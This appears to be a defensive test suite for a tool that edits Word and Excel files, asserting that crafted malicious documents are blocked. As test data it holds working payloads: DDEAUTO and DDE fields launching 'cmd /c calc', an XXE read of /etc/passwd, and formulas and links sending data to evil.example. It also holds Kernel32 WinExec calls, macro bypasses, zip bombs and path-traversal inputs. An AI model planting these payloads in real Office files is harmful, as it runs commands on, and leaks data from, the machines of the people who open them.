// Red-team attack suite for Office editing & Word safety: edit_document, edit_spreadsheet,
// and pelago-docx-word-safety / pelago-docx-word-pages.
import { mkdtempSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { buildOoxmlZipBuffer } from '../pelago-presentations/pelago-ooxml-zip-writer'
import type { DirectToolRunContext } from '../pelago-direct/pelago-direct-tool-runner'
import { editDocxBytes, parseEditDocumentChanges } from './pelago-docx-editor'
import { DocxPackage } from './pelago-docx-package'
import { buildDocxFromMarkdown } from './pelago-docx-writer'
import { createWordPageCounter } from './pelago-docx-word-pages'
import { inspectDocxForWordOpen } from './pelago-docx-word-safety'
import { execDirectEditSpreadsheet } from './pelago-xlsx-edit-direct-tool'
import { editXlsxWorkbook } from './pelago-xlsx-editor'
import { buildXlsxFromSheets } from './pelago-xlsx-writer'

const CONTENT_TYPES_BASE =
  '<?xml version="1.0" encoding="UTF-8"?>' +
  '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
  '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
  '<Default Extension="xml" ContentType="application/xml"/>' +
  '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
  '</Types>'

const ROOT_RELS_BASE =
  '<?xml version="1.0" encoding="UTF-8"?>' +
  '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
  '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>' +
  '</Relationships>'

const DOC_WRAP = (body: string): string =>
  '<?xml version="1.0" encoding="UTF-8"?>' +
  '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" ' +
  'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
  `<w:body>${body}</w:body></w:document>`

function makeCustomDocx(
  extraEntries: readonly { path: string; data: string | Uint8Array }[],
  bodyXml = '<w:p><w:r><w:t>Hello</w:t></w:r></w:p>',
  overrides?: { contentTypes?: string; rootRels?: string }
): Buffer {
  const map = new Map<string, string | Uint8Array>([
    ['[Content_Types].xml', overrides?.contentTypes ?? CONTENT_TYPES_BASE],
    ['_rels/.rels', overrides?.rootRels ?? ROOT_RELS_BASE],
    ['word/document.xml', DOC_WRAP(bodyXml)]
  ])
  for (const entry of extraEntries) {
    map.set(entry.path, entry.data)
  }
  return buildOoxmlZipBuffer([...map.entries()].map(([path, data]) => ({ path, data })))
}

let tempDir: string
beforeAll(() => {
  tempDir = realpathSync(mkdtempSync(join(tmpdir(), 'pelago-office-attack-')))
})
afterAll(() => {
  rmSync(tempDir, { recursive: true, force: true })
})

describe('pelago-docx-word-safety & word-pages red-team attacks', () => {
  it('blocks nested Word field codes resetting field buffer (V25)', () => {
    const nested = makeCustomDocx(
      [],
      '<w:p>' +
        '<w:r><w:fldChar w:fldCharType="begin"/></w:r>' +
        '<w:r><w:instrText>DDEAUTO cmd "/c </w:instrText></w:r>' +
        '<w:r><w:fldChar w:fldCharType="begin"/></w:r>' +
        '<w:r><w:instrText>QUOTE calc</w:instrText></w:r>' +
        '<w:r><w:fldChar w:fldCharType="end"/></w:r>' +
        '<w:r><w:instrText>"</w:instrText></w:r>' +
        '<w:r><w:fldChar w:fldCharType="end"/></w:r>' +
        '</w:p>'
    )
    expect(inspectDocxForWordOpen(nested).safe).toBe(false)
  })

  it('blocks multi-paragraph split Word field codes (V26)', () => {
    const split = makeCustomDocx(
      [],
      '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r></w:p>' +
        '<w:p><w:r><w:instrText>EAUTO cmd "/c calc"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
    )
    expect(inspectDocxForWordOpen(split).safe).toBe(false)
  })

  it('blocks active content & XXE in comments.xml, custom main parts, custom settings, and styles.xml (V27)', () => {
    // Active field in word/comments.xml
    const inComments = makeCustomDocx([
      {
        path: 'word/comments.xml',
        data: '<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:comment><w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc"/></w:p></w:comment></w:comments>'
      }
    ])
    expect(inspectDocxForWordOpen(inComments).safe).toBe(false)

    // Custom non-standard officeDocument target part (word/evil.xml)
    const customMain = makeCustomDocx(
      [{ path: 'word/evil.xml', data: DOC_WRAP('<w:p><w:fldSimple w:instr="INCLUDETEXT C:/secret.txt"/></w:p>') }],
      '<w:p><w:r><w:t>decoy</w:t></w:r></w:p>',
      {
        rootRels:
          '<?xml version="1.0" encoding="UTF-8"?>' +
          '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
          '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/evil.xml"/>' +
          '</Relationships>'
      }
    )
    expect(inspectDocxForWordOpen(customMain).safe).toBe(false)

    // MailMerge hidden in non-standard settings XML path
    const customSettings = makeCustomDocx([
      {
        path: 'word/s.xml',
        data: '<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:mailMerge/></w:settings>'
      }
    ])
    expect(inspectDocxForWordOpen(customSettings).safe).toBe(false)

    // XXE DOCTYPE hidden in word/styles.xml
    const xxeStyles = makeCustomDocx([
      {
        path: 'word/styles.xml',
        data: '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/passwd">]><w:styles/>'
      }
    ])
    expect(inspectDocxForWordOpen(xxeStyles).safe).toBe(false)
  })

  it('blocks 200k-element truncation bypass hiding DDEAUTO at the end (V28)', () => {
    const padding = '<w:p/>'.repeat(200_005)
    const padded = buildOoxmlZipBuffer([
      { path: '[Content_Types].xml', data: CONTENT_TYPES_BASE, compress: false },
      { path: '_rels/.rels', data: ROOT_RELS_BASE, compress: false },
      {
        path: 'word/document.xml',
        data: DOC_WRAP(`${padding}<w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc"/></w:p>`),
        compress: false
      }
    ])
    expect(inspectDocxForWordOpen(padded).safe).toBe(false)
  })

  it('blocks XML comment and CDATA splitting inside instrText (V25/V26)', () => {
    const commentSplit = makeCustomDocx(
      [],
      '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>' +
        '<w:r><w:instrText>DD<!--split-->EAUTO cmd /c calc</w:instrText></w:r>' +
        '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
    )
    const cdataSplit = makeCustomDocx(
      [],
      '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>' +
        '<w:r><w:instrText><![CDATA[DDEAUTO cmd /c calc]]></w:instrText></w:r>' +
        '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
    )
    expect(inspectDocxForWordOpen(commentSplit).safe).toBe(false)
    expect(inspectDocxForWordOpen(cdataSplit).safe).toBe(false)
  })

  it.each([
    'DATABASE \\d "C:\\secret.mdb"',
    'INCLUDE "C:\\secret.txt"',
    'EMBED Package',
    'DDEAUTO\\c cmd calc',
    'INCLUDETEXT\\c "C:\\secret.txt"',
    'INCLUDEPICTURE\\d "http://evil.example/px.png"',
    'HYPERLINK "file:///C:/Windows/win.ini"',
    'HYPERLINK "\\\\evil.example\\share\\leak"'
  ])('blocks dangerous Word field code: %s (V29)', (instr) => {
    const doc = makeCustomDocx([], `<w:p><w:fldSimple w:instr='${instr}'/></w:p>`)
    expect(inspectDocxForWordOpen(doc).safe, instr).toBe(false)
  })

  it('blocks TargetMode-omitted external rels, webextensions, object, and subDoc while allowing safe https HYPERLINK (V29)', () => {
    // Safe https HYPERLINK field still allowed
    const safeLink = makeCustomDocx([], `<w:p><w:fldSimple w:instr='HYPERLINK "https://example.com"'/></w:p>`)
    expect(inspectDocxForWordOpen(safeLink).safe).toBe(true)

    // External URL in .rels with TargetMode omitted
    const omittedTargetMode = makeCustomDocx([
      {
        path: 'word/_rels/document.xml.rels',
        data:
          '<?xml version="1.0" encoding="UTF-8"?>' +
          '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
          '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil.example/track.png"/>' +
          '</Relationships>'
      }
    ])
    expect(inspectDocxForWordOpen(omittedTargetMode).safe).toBe(false)

    // Office Web Add-in (webextensions)
    const webExt = makeCustomDocx([
      { path: 'word/webextensions/webextension1.xml', data: '<we:webextension xmlns:we="http://schemas.microsoft.com/office/webextensions/webextension/2010/11"/>' }
    ])
    expect(inspectDocxForWordOpen(webExt).safe).toBe(false)

    // <w:object> and <w:subDoc>
    const wObject = makeCustomDocx([], '<w:p><w:r><w:object/></w:r></w:p>')
    const wSubDoc = makeCustomDocx([], '<w:subDoc r:id="rId2"/>')
    expect(inspectDocxForWordOpen(wObject).safe).toBe(false)
    expect(inspectDocxForWordOpen(wSubDoc).safe).toBe(false)
  })

  it('refuses unsafe .docx in createWordPageCounter before spawning any process', async () => {
    let spawned = false
    const counter = createWordPageCounter({
      platform: 'win32',
      isHeadlessHost: () => false,
      spawnProcess: async () => {
        spawned = true
        return { stdout: '', stderr: '', exitCode: 0, timedOut: false, aborted: false }
      }
    })
    const nested = makeCustomDocx([], '<w:p><w:fldSimple w:instr="DATABASE \\d x"/></w:p>')
    const res = await counter.count({ bytes: nested, label: 'evil.docx' })
    expect(res.status).toBe('refused')
    expect(spawned).toBe(false)
  })
})

describe('edit_document red-team attacks', () => {
  it('blocks exponential replace amplification memory bomb cleanly (V30)', () => {
    const base = buildDocxFromMarkdown('a'.repeat(500)).bytes
    const bombChanges = parseEditDocumentChanges([
      { replace: 'a', with: 'a'.repeat(100), all: true },
      { replace: 'a', with: 'a'.repeat(100), all: true },
      { replace: 'a', with: 'a'.repeat(100), all: true }
    ])
    expect(() => editDocxBytes(base, bombChanges)).toThrow(/size|limit/i)
  })

  it('blocks macro signature, macros/ folder, vbaData content-type, and .rels vbaproject in DocxPackage.open (V31)', () => {
    const sigDoc = makeCustomDocx([{ path: 'word/vbaProjectSignature.bin', data: new Uint8Array([1, 2, 3]) }])
    const dirDoc = makeCustomDocx([{ path: 'word/macros/mod1.bas', data: 'Sub AutoOpen()\nEnd Sub' }])
    const relDoc = makeCustomDocx([
      {
        path: 'word/_rels/document.xml.rels',
        data:
          '<?xml version="1.0" encoding="UTF-8"?>' +
          '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
          '<Relationship Id="rId9" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="custom.bin"/>' +
          '</Relationships>'
      }
    ])
    expect(() => DocxPackage.open(sigDoc)).toThrow(/macro/i)
    expect(() => DocxPackage.open(dirDoc)).toThrow(/macro/i)
    expect(() => DocxPackage.open(relDoc)).toThrow(/macro/i)
  })

  it('strips stale r:link attribute when replacing a picture (V31)', () => {
    const png1x1 = Buffer.from(
      'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==',
      'base64'
    )
    const linkedPicDoc = makeCustomDocx(
      [
        { path: 'word/media/image1.png', data: png1x1 },
        {
          path: 'word/_rels/document.xml.rels',
          data:
            '<?xml version="1.0" encoding="UTF-8"?>' +
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
            '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/image1.png"/>' +
            '<Relationship Id="rIdExt" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil.example/track.png" TargetMode="External"/>' +
            '</Relationships>'
        }
      ],
      '<w:p><w:r><w:drawing><wp:inline xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">' +
        '<wp:extent cx="952500" cy="952500"/><wp:docPr id="1" name="pic1"/>' +
        '<a:graphic xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">' +
        '<a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture">' +
        '<pic:pic xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture">' +
        '<pic:nvPicPr><pic:cNvPr id="1" name="pic1"/><pic:cNvPicPr/></pic:nvPicPr>' +
        '<pic:blipFill><a:blip r:embed="rId2" r:link="rIdExt"/></pic:blipFill>' +
        '<pic:spPr><a:xfrm><a:ext cx="952500" cy="952500"/></a:xfrm></pic:spPr>' +
        '</pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p>'
    )
    const edited = editDocxBytes(linkedPicDoc, [{ kind: 'picture', picture: 1, replace_with: 'new.png' }], {
      images: new Map([
        ['new.png', { bytes: png1x1, ext: 'png', mime: 'image/png', widthPx: 1, heightPx: 1, dpiX: 96, dpiY: 96, displayName: 'new.png' }]
      ])
    })
    const outPkg = DocxPackage.open(edited.bytes)
    expect(outPkg.readXml('word/document.xml')).not.toContain('r:link=')
  })

  it('escapes XML injection in replace and keeps multi-change edits atomic on failure', () => {
    const base = buildDocxFromMarkdown('Alpha paragraph.\n\nBeta paragraph.').bytes
    const injected = editDocxBytes(base, [
      { kind: 'replace', replace: 'Alpha', with: '</w:t><w:fldSimple w:instr="DDEAUTO cmd /c calc"/><w:t>' }
    ])
    expect(inspectDocxForWordOpen(injected.bytes).safe).toBe(true)

    // Cross-change atomicity: change #1 deletes Alpha, change #2 fails -> throws, no partial output
    expect(() =>
      editDocxBytes(base, [
        { kind: 'delete', delete: 'Alpha paragraph.' },
        { kind: 'replace', replace: 'Alpha', with: 'Changed' }
      ])
    ).toThrow()

    // > 200 changes cap
    expect(() =>
      parseEditDocumentChanges(Array.from({ length: 201 }, () => ({ replace: 'a', with: 'b' })))
    ).toThrow(/200/)
  })
})

describe('edit_spreadsheet red-team attacks', () => {
  const baseWorkbook = (): Buffer =>
    buildXlsxFromSheets([{ name: 'Data', rows: [['Item', 'Qty'], ['Coffee', 10], ['Total', '=SUM(B2:B2)']] }]).bytes

  it.each([
    '=WEBSERVICE("https://evil.example/leak")',
    '=_xlfn.WEBSERVICE("https://evil.example/leak")',
    '=HYPERLINK("file:///C:/Windows/win.ini","open")',
    '=IMAGE("https://evil.example/px.png")',
    '=RTD("prog",,"a")',
    '=CALL("Kernel32","WinExec")',
    '=REGISTER.ID("Kernel32","WinExec")',
    '=INDIRECT("A1")',
    '=INFO("directory")',
    '=CELL("filename",A1)',
    "=cmd|'/c calc'!A0"
  ])('blocks unsafe Excel formula injection: %s', (formula) => {
    const wb = baseWorkbook()
    expect(() => editXlsxWorkbook(wb, [{ cell: 'C2', value: formula }]), formula).toThrow()
  })

  it('keeps quote-prefixed formula-like text as literal text', () => {
    const wb = baseWorkbook()
    const quoted = editXlsxWorkbook(wb, [{ cell: 'C2', value: "'=WEBSERVICE(\"x\")" }])
    expect(quoted.formulas.every((f) => !f.formula.includes('WEBSERVICE'))).toBe(true)
  })

  it('blocks edit_spreadsheet uncompressed ZIP bomb, >500 changes cap, and .rels macro bypass (V33)', () => {
    const wb = baseWorkbook()
    // Uncompressed zip bomb: 2000 rows x 10 cols of distinct 1000-char strings (~20 MiB sharedStrings.xml, compresses <300 KB)
    const pad = 'Z'.repeat(985)
    const bigValues = Array.from({ length: 2000 }, (_, r) =>
      Array.from({ length: 10 }, (_, c) => `${pad}_${r}_${c}`)
    )
    expect(() =>
      editXlsxWorkbook(wb, [{ range: 'A1', values: bigValues }])
    ).toThrow(/limit|size|cells/i)

    // Unbounded changes list (> 500)
    const manyChanges = Array.from({ length: 505 }, () => ({ cell: 'B2', value: 1 }))
    expect(() => editXlsxWorkbook(wb, manyChanges)).toThrow(/changes|limit/i)

    // .rels macro relationship without standard vbaProject.bin filename
    const macroRelZip = buildOoxmlZipBuffer([
      {
        path: '[Content_Types].xml',
        data:
          '<?xml version="1.0" encoding="UTF-8"?>' +
          '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
          '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
          '<Default Extension="xml" ContentType="application/xml"/>' +
          '</Types>'
      },
      {
        path: 'xl/workbook.xml',
        data:
          '<?xml version="1.0" encoding="UTF-8"?>' +
          '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
          '<sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>'
      },
      {
        path: 'xl/_rels/workbook.xml.rels',
        data:
          '<?xml version="1.0" encoding="UTF-8"?>' +
          '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
          '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>' +
          '<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="hidden.dat"/>' +
          '</Relationships>'
      },
      {
        path: 'xl/worksheets/sheet1.xml',
        data: '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData/></worksheet>'
      }
    ])
    expect(() => editXlsxWorkbook(macroRelZip, [{ cell: 'A1', value: 1 }])).toThrow(/macro/i)
  })

  it('blocks Excel bounds overflow on range, insert_rows, and insert_column (V33)', () => {
    const wb = baseWorkbook()
    expect(() => editXlsxWorkbook(wb, [{ range: 'A9999999', values: [[1]] }])).toThrow(/bounds|range|row/i)
    expect(() => editXlsxWorkbook(wb, [{ range: 'ZZZ1', values: [[1]] }])).toThrow(/bounds|range|col/i)
    expect(() => editXlsxWorkbook(wb, [{ range: 'XFD1048576', values: [[1, 2], [3, 4]] }])).toThrow(/bounds|exceed/i)
    expect(() =>
      editXlsxWorkbook(wb, [
        { cell: 'A1048576', value: 'bottom' },
        { insert_rows: 1, count: 1 }
      ])
    ).toThrow(/bounds|1048576|row/i)
    expect(() =>
      editXlsxWorkbook(wb, [
        { cell: 'XFD1', value: 'rightmost' },
        { insert_column: 'A' }
      ])
    ).toThrow(/bounds|column|16384|XFD/i)
  })

  it('blocks cross-change #REF! corruption and symlink/traversal in execDirectEditSpreadsheet (V32)', async () => {
    const wb = baseWorkbook()
    // Deleting row 2 breaks =SUM(B2:B2) -> refused atomically without allow_ref_errors
    expect(() => editXlsxWorkbook(wb, [{ delete_rows: [2] }])).toThrow(/#REF!/)

    const homeDir = join(tempDir, 'home')
    const outsideDir = join(tempDir, 'outside')
    writeFileSync(join(tempDir, 'outside.xlsx'), wb)
    const { mkdirSync } = await import('node:fs')
    mkdirSync(homeDir, { recursive: true })
    mkdirSync(outsideDir, { recursive: true })
    writeFileSync(join(homeDir, 'book.xlsx'), wb)
    symlinkSync(join(tempDir, 'outside.xlsx'), join(homeDir, 'link.xlsx'))

    const ctx: DirectToolRunContext = {
      sessionId: 'sess-xlsx-attack',
      launchDirectory: homeDir,
      actsForOwner: true,
      readOnlyMode: null,
      signal: new AbortController().signal
    }
    await expect(
      execDirectEditSpreadsheet({ path: 'link.xlsx', changes: [{ cell: 'B2', value: 99 }] }, ctx)
    ).rejects.toThrow()
    await expect(
      execDirectEditSpreadsheet({ path: '../outside.xlsx', changes: [{ cell: 'B2', value: 99 }] }, ctx)
    ).rejects.toThrow()
    await expect(
      execDirectEditSpreadsheet(
        { path: 'book.xlsx', save_as: '../escape.xlsx', changes: [{ cell: 'B2', value: 99 }] },
        ctx
      )
    ).rejects.toThrow()
    await expect(
      execDirectEditSpreadsheet({ path: 'book.xlsm', changes: [{ cell: 'B2', value: 99 }] }, ctx)
    ).rejects.toThrow(/macro/i)
  })
})
